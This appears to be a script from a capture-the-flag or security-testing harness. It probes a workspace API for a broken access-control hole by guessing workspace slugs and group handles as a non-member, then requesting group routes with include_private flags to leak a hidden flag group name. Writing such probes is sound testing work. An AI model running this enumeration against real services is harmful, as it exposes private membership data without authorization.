#!/usr/bin/env bash
# ATTACK: read a workspace's user groups as a stranger (targets FLAG_GROUP_NAME).
# RULE:   groups are visible to workspace members only; an invite_only workspace shows a
#         non-member nothing, so its group names must stay hidden.
# WHY IT MAY WORK: the group list and single-group routes are side routes that often get no
#         membership check of their own; a build can guard the workspace detail yet still
#         answer /groups to anyone, or leak the name through a per-handle route.
# HOW:    scout, then guess slugs (scout's own, _lib's guesses, and same-digit siblings under
#         common workspace names), GET /groups (plain + include flags) on each, and for the
#         ones that are not 404 GET /groups/{handle} for seen and common handles.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
import re
t, me = outsider()
scout(t)
WS = ["board", "team", "hq", "exec", "execs", "leadership", "acme", "corp", "company", "staff", "org", "work"]
digs = set(d for s in (KNOWN["slugs"] | KNOWN["usernames"]) for d in re.findall(r"\d+", s))
cands, seen = [], set()
for s in list(KNOWN["slugs"]) + slug_guesses() + [w + d for d in digs for w in WS] + [w + "-" + d for d in digs for w in WS]:
    if s not in seen:
        seen.add(s); cands.append(s)
handles = sorted(set(KNOWN["handles"]) | {"leads", "admins", "admin", "owners", "staff", "team", "everyone", "members"})
live = []
for s in cands:
    if not alive(): break
    r = get(f"/api/workspaces/{s}/groups", t)
    get(f"/api/workspaces/{s}/groups?include_private=1&include_archived=1&all=1", t)
    if r.status not in (0, 404): live.append(s)
for s in live:
    for h in handles:
        if not alive(): break
        get(f"/api/workspaces/{s}/groups/{h}", t)
PY
